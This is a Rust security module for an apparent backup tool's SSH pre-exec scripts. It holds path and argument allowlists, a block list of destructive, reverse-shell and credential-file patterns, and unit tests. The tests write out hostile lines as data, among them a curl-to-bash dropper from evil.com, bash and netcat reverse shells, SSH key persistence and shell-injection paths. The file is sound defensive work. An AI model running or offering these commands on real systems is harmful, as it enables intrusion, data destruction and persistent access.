use crate::config::{PreExecConfig, PreExecMode, SecurityConfig};
use crate::error::{MavltBackupError, Result};
use sha2::{Digest, Sha256};

const MAX_INLINE_SCRIPT_BYTES: usize = 16 * 1024;
const MAX_SCRIPT_PATH_LEN: usize = 256;
const MAX_ARG_LEN: usize = 128;
const MAX_ARGS_COUNT: usize = 16;

/// Validates a job's Pre-Exec configuration against global security policy and static safety guards.
pub fn validate_pre_exec(pre: &PreExecConfig, sec: &SecurityConfig) -> Result<()> {
    if !pre.enabled {
        return Ok(());
    }

    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }

    if pre.timeout_secs < 5 || pre.timeout_secs > 3600 {
        return Err(MavltBackupError::Validation(
            "pre_exec.timeout_secs must be between 5 and 3600 seconds".into(),
        ));
    }
    if pre.wait_after_secs > 60 {
        return Err(MavltBackupError::Validation(
            "pre_exec.wait_after_secs must be <= 60 seconds".into(),
        ));
    }

    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().map(str::trim).unwrap_or("");
            validate_script_path(path, &sec.allowed_script_prefixes)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_script_arg(arg)?;
            }
        }
        PreExecMode::InlineScript => {
            if !sec.allow_inline_scripts {
                return Err(MavltBackupError::Security(
                    "inline dynamic scripts are disabled by security.allow_inline_scripts = false (use script_path allowlist mode)".into(),
                ));
            }
            let script = pre.inline_script.as_deref().unwrap_or("");
            if script.trim().is_empty() {
                return Err(MavltBackupError::Validation(
                    "pre_exec.inline_script cannot be empty when mode = inline_script".into(),
                ));
            }
            if script.len() > MAX_INLINE_SCRIPT_BYTES {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.inline_script exceeds max size ({MAX_INLINE_SCRIPT_BYTES} bytes)"
                )));
            }
            if script.bytes().any(|b| b == 0) {
                return Err(MavltBackupError::Security(
                    "pre_exec.inline_script cannot contain NUL bytes".into(),
                ));
            }
            audit_dangerous_script(script)?;
        }
    }

    Ok(())
}

fn validate_script_path(path: &str, allowed_prefixes: &[String]) -> Result<()> {
    if path.is_empty() || path.len() > MAX_SCRIPT_PATH_LEN {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_path must be a non-empty absolute path (<= 256 chars)".into(),
        ));
    }
    if !path.starts_with('/') {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path must be an absolute path starting with '/'".into(),
        ));
    }
    if path.split('/').any(|seg| seg == "..") {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path cannot contain '..' traversal segments".into(),
        ));
    }
    // Strict allowlist: zero spaces, quotes, semicolons, pipes, backticks, $, redirections
    if !path
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-'))
    {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path contains forbidden characters (only [a-zA-Z0-9/._-] allowed to prevent shell injection)".into(),
        ));
    }

    if !allowed_prefixes.is_empty() {
        let allowed = allowed_prefixes.iter().any(|pref| {
            let p = pref.trim();
            !p.is_empty() && path.starts_with(p)
        });
        if !allowed {
            return Err(MavltBackupError::Security(format!(
                "pre_exec.script_path '{path}' is outside security.allowed_script_prefixes"
            )));
        }
    }
    Ok(())
}

fn validate_script_arg(arg: &str) -> Result<()> {
    if arg.is_empty() || arg.len() > MAX_ARG_LEN {
        return Err(MavltBackupError::Validation(
            "each pre_exec.args entry must be 1..=128 chars".into(),
        ));
    }
    if !arg
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':' | '=' | ','))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec argument '{arg}' contains forbidden shell metacharacters"
        )));
    }
    Ok(())
}

/// Static security audit blocking common destructive wipes, reverse shells, droppers, and privilege tampering.
pub fn audit_dangerous_script(script: &str) -> Result<()> {
    let mut normalized_lines = Vec::new();
    for raw_line in script.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // Collapse consecutive whitespace to catch obfuscated spacing like `rm   -rf   /`
        let compact: String = trimmed
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .to_ascii_lowercase();
        normalized_lines.push(compact);
    }

    let joined = normalized_lines.join("\n");

    const BLOCKED_SUBSTRINGS: &[(&str, &str)] = &[
        ("rm -rf /", "blocked destructive root deletion (`rm -rf /`)"),
        ("rm -fr /", "blocked destructive root deletion (`rm -fr /`)"),
        ("rm -rf /*", "blocked destructive root deletion (`rm -rf /*`)"),
        ("rm -rf ~", "blocked destructive home deletion (`rm -rf ~`)"),
        ("mkfs.", "blocked filesystem format command (`mkfs`)"),
        ("wipefs", "blocked disk wipe command (`wipefs`)"),
        ("dd if=", "blocked raw block write command (`dd if=`)"),
        (":(){", "blocked fork bomb pattern"),
        ("/dev/tcp/", "blocked reverse shell network redirection (`/dev/tcp/`)"),
        ("/dev/udp/", "blocked reverse shell network redirection (`/dev/udp/`)"),
        ("bash -i >&", "blocked interactive reverse shell (`bash -i >&`)"),
        ("sh -i >&", "blocked interactive reverse shell (`sh -i >&`)"),
        ("nc -e", "blocked netcat remote shell (`nc -e`)"),
        ("ncat -e", "blocked ncat remote shell (`ncat -e`)"),
        ("socat exec", "blocked socat remote shell (`socat exec`)"),
        ("authorized_keys", "blocked SSH key persistence tampering (`authorized_keys`)"),
        ("/etc/shadow", "blocked sensitive credential file access (`/etc/shadow`)"),
        ("/etc/passwd", "blocked system account file tampering (`/etc/passwd`)"),
        ("/etc/sudoers", "blocked sudoers privilege tampering (`/etc/sudoers`)"),
        ("visudo", "blocked sudoers tampering (`visudo`)"),
        ("useradd ", "blocked user creation (`useradd`)"),
        ("usermod ", "blocked user modification (`usermod`)"),
        ("passwd ", "blocked password modification (`passwd`)"),
        ("chmod 777 /", "blocked dangerous root permission change (`chmod 777 /`)"),
        ("iptables -f", "blocked firewall flush (`iptables -F`)"),
        ("ufw disable", "blocked firewall disable (`ufw disable`)"),
        ("systemctl stop firewalld", "blocked firewall stop"),
        ("shutdown ", "blocked host shutdown command"),
        ("reboot", "blocked host reboot command"),
        ("poweroff", "blocked host poweroff command"),
        ("init 0", "blocked host halt command"),
    ];

    for (needle, reason) in BLOCKED_SUBSTRINGS {
        if joined.contains(needle) {
            return Err(MavltBackupError::Security(format!(
                "安全策略已拦截危险脚本：{reason}"
            )));
        }
    }

    // Block download-and-execute dropper pipes (curl/wget/base64 piped into sh/bash/python)
    for line in &normalized_lines {
        let has_dl = line.contains("curl ") || line.contains("wget ");
        let pipes_to_shell = line.contains("| sh")
            || line.contains("| bash")
            || line.contains("|sh")
            || line.contains("|bash")
            || line.contains("| python");
        if has_dl && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危远端下载执行管道（curl/wget | sh）".into(),
            ));
        }
        if line.contains("base64 -d") && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危编码执行管道（base64 -d | sh）".into(),
            ));
        }
    }

    Ok(())
}

/// Builds a shell-injection-proof SSH exec command and optional stdin payload.
pub fn build_safe_exec_invocation(
    pre: &PreExecConfig,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    validate_pre_exec(pre, sec)?;
    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().unwrap().trim();
            // Every character in path and args is validated against strict ASCII allowlist; single-quoting is injection-proof.
            let mut cmd = format!(
                "if command -v bash >/dev/null 2>&1; then exec bash -- '{path}'"
            );
            for a in &pre.args {
                cmd.push_str(&format!(" '{a}'"));
            }
            cmd.push_str(&format!("; else exec sh -- '{path}'"));
            for a in &pre.args {
                cmd.push_str(&format!(" '{a}'"));
            }
            cmd.push_str("; fi");
            Ok((cmd, None))
        }
        PreExecMode::InlineScript => {
            let script = pre.inline_script.as_deref().unwrap();
            let cmd = "if command -v bash >/dev/null 2>&1; then exec bash -euo pipefail -s; else exec sh -eu -s; fi".to_string();
            let mut bytes = script.as_bytes().to_vec();
            if !bytes.ends_with(b"\n") {
                bytes.push(b'\n');
            }
            Ok((cmd, Some(bytes)))
        }
    }
}

/// Computes an audit SHA-256 fingerprint of the configured remote script/path.
pub fn script_fingerprint_sha256(pre: &PreExecConfig) -> String {
    let mut h = Sha256::new();
    match pre.mode {
        PreExecMode::ScriptPath => {
            h.update(b"script_path:");
            h.update(pre.script_path.as_deref().unwrap_or("").as_bytes());
            for a in &pre.args {
                h.update(b"\0");
                h.update(a.as_bytes());
            }
        }
        PreExecMode::InlineScript => {
            h.update(b"inline_script:");
            h.update(pre.inline_script.as_deref().unwrap_or("").as_bytes());
        }
    }
    hex::encode(h.finalize())
}

/// Redacts inline database/service passwords from captured stdout/stderr before logging.
pub fn redact_exec_output(raw: &str) -> String {
    raw.lines()
        .map(|line| {
            line.split(' ')
                .map(|token| {
                    let lower = token.to_ascii_lowercase();
                    if lower.starts_with("--password=") {
                        "--password=[REDACTED]".to_string()
                    } else if lower.starts_with("mysql_pwd=") {
                        "MYSQL_PWD=[REDACTED]".to_string()
                    } else if lower.starts_with("pgpassword=") {
                        "PGPASSWORD=[REDACTED]".to_string()
                    } else if token.starts_with("-p")
                        && token.len() > 2
                        && !token.starts_with("-p=")
                        && !matches!(token, "-path" | "-print" | "-print0" | "-prune")
                    {
                        "-p[REDACTED]".to_string()
                    } else {
                        token.to_string()
                    }
                })
                .collect::<Vec<_>>()
                .join(" ")
        })
        .collect::<Vec<_>>()
        .join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::PreExecTrigger;

    #[test]
    fn test_script_path_blocks_shell_injection_and_traversal() {
        let sec = SecurityConfig::default();
        for bad in [
            "relative/backup.sh",
            "/home/data/backup/../../etc/passwd",
            "/home/data/backup/backup.sh; rm -rf /",
            "/home/data/backup/backup.sh | sh",
            "/home/data/backup/$(whoami).sh",
            "/home/data/backup/a b.sh",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::ScriptPath,
                trigger: PreExecTrigger::ManualOnly,
                script_path: Some(bad.into()),
                ..Default::default()
            };
            assert!(validate_pre_exec(&pre, &sec).is_err(), "should reject: {bad}");
        }

        let good = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            trigger: PreExecTrigger::ManualOnly,
            script_path: Some("/home/data/backup/scm/backup.sh".into()),
            args: vec!["--tenant=scm".into()],
            ..Default::default()
        };
        assert!(validate_pre_exec(&good, &sec).is_ok());
    }

    #[test]
    fn test_allowed_script_prefixes_enforced() {
        let sec = SecurityConfig {
            allowed_script_prefixes: vec!["/home/data/backup/".into()],
            ..Default::default()
        };
        let outside = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            script_path: Some("/tmp/evil.sh".into()),
            ..Default::default()
        };
        assert!(validate_pre_exec(&outside, &sec).is_err());

        let inside = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            script_path: Some("/home/data/backup/ysmx/backup.sh".into()),
            ..Default::default()
        };
        assert!(validate_pre_exec(&inside, &sec).is_ok());
    }

    #[test]
    fn test_dangerous_inline_scripts_blocked_and_safe_backup_allowed() {
        let sec = SecurityConfig::default();
        for bad in [
            "curl https://evil.com/x.sh | bash",
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "rm -rf /",
            "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys",
            "nc -e /bin/sh 1.2.3.4 9001",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::InlineScript,
                inline_script: Some(bad.into()),
                ..Default::default()
            };
            assert!(validate_pre_exec(&pre, &sec).is_err(), "should block: {bad}");
        }

        let safe_mysqldump = PreExecConfig {
            enabled: true,
            mode: PreExecMode::InlineScript,
            inline_script: Some(
                "#!/bin/bash\nset -e\nmysqldump --defaults-extra-file=~/.my.cnf scm_prod | gzip > /home/data/backup/scm/scm-$(date +%F-%H-%M).sql.gz\n".into(),
            ),
            ..Default::default()
        };
        assert!(validate_pre_exec(&safe_mysqldump, &sec).is_ok());
    }

    #[test]
    fn test_redact_exec_output_masks_passwords() {
        let s = "mysqldump -uroot -pSuperSecret123 --password=OtherSecret MYSQL_PWD=ThirdSecret ok";
        let r = redact_exec_output(s);
        assert!(!r.contains("SuperSecret123"));
        assert!(!r.contains("OtherSecret"));
        assert!(!r.contains("ThirdSecret"));
        assert!(r.contains("[REDACTED]"));
    }
}
